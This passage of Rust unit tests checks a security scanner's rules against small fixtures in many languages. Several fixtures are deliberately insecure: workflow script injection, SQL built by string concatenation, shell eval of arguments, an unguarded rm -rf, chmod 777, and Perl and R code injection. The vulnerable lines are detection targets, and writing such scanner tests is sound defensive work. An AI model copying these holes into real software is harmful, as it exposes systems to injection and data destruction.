        assert!(hits.contains(&("container-runs-as-root", 3)), "{hits:?}");
        assert!(hits.contains(&("secret-in-image", 4)));
        assert!(hits.contains(&("remote-script-exec", 5)));
        assert!(hits.contains(&("unpinned-base-image", 3)));
        assert!(!hits.contains(&("unpinned-base-image", 1)));
        let ok = "FROM node:20\nUSER node\n";
        assert!(rules_hit(K::Dockerfile, ok).is_empty());
    }

    #[test]
    fn workflow_injection_unpinned_and_env() {
        let src = "on:\n  issues:\n    types: [opened]\nenv:\n  TOKEN: ${{ secrets.DEPLOY_TOKEN }}\njobs:\n  greet:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: some-org/some-action@v1\n      - uses: some-org/pinned@0123456789abcdef0123456789abcdef01234567\n      - run: |\n          echo \"Thanks for ${{ github.event.issue.title }}\"\n      - run: echo ${{ github.event.issue.number }}\n";
        let hits = rules_hit(K::Workflow, src);
        assert!(hits.contains(&("ci-secret-in-env", 5)), "{hits:?}");
        assert!(hits.contains(&("ci-unpinned-action", 11)));
        assert!(!hits.iter().any(|h| h.0 == "ci-unpinned-action" && (h.1 == 10 || h.1 == 12)));
        assert!(hits.contains(&("ci-script-injection", 14)));
        assert!(!hits.contains(&("ci-script-injection", 15)));
    }

    #[test]
    fn k8s_sql_shell_templates() {
        let k = "apiVersion: v1\nkind: Pod\nspec:\n  containers:\n    - name: a\n      securityContext:\n        privileged: true\n";
        assert!(rules_hit(K::Yaml, k).contains(&("container-runs-as-root", 7)));
        let plain = "name: x\nprivileged: true\n";
        assert!(rules_hit(K::Yaml, plain).is_empty());
        let sql = "CREATE PROCEDURE find @name NVARCHAR(50) AS\nEXEC('SELECT * FROM users WHERE name = ''' + @name + '''');\nEXEC sp_executesql N'SELECT * FROM users WHERE name = @n', N'@n NVARCHAR(50)', @n = @name;\n";
        let h = rules_hit(K::Sql, sql);
        assert!(h.contains(&("sql-injection", 2)), "{h:?}");
        assert!(!h.contains(&("sql-injection", 3)));
        let sh = "#!/bin/sh\neval \"$1\"\nrm -rf $BUILD_DIR/\nrm -rf \"${BUILD_DIR:?}/\"\nchmod 777 /srv/app\n";
        let h = rules_hit(K::Shell, sh);
        assert!(h.contains(&("code-injection", 2)) && h.contains(&("command-injection", 3)) && !h.contains(&("command-injection", 4)) && h.contains(&("world-writable", 5)), "{h:?}");
        assert!(rules_hit(K::Vue, "<div v-html=\"comment.body\"></div>").contains(&("xss", 1)));
        assert!(rules_hit(K::Svelte, "<p>{@html bio}</p>").contains(&("xss", 1)));
        assert!(rules_hit(K::Html, "<a href=\"x\" target=\"_blank\" rel=\"noopener\">x</a>").is_empty());
    }

    #[test]
    fn perl_r_objc() {
        assert!(rules_hit(K::Perl, "my $out = `ls $dir`;").contains(&("command-injection", 1)));
        assert!(rules_hit(K::Perl, "$dbh->do(\"DELETE FROM t WHERE id = $id\");").contains(&("sql-injection", 1)));
        assert!(rules_hit(K::R, "eval(parse(text = input$expr))").contains(&("code-injection", 1)));
        assert!(rules_hit(K::ObjC, "sqlite3_exec(db, [[NSString stringWithFormat:@\"SELECT * FROM t WHERE n='%@'\", name] UTF8String], NULL, NULL, &err);").contains(&("sql-injection", 1)));
    }
}
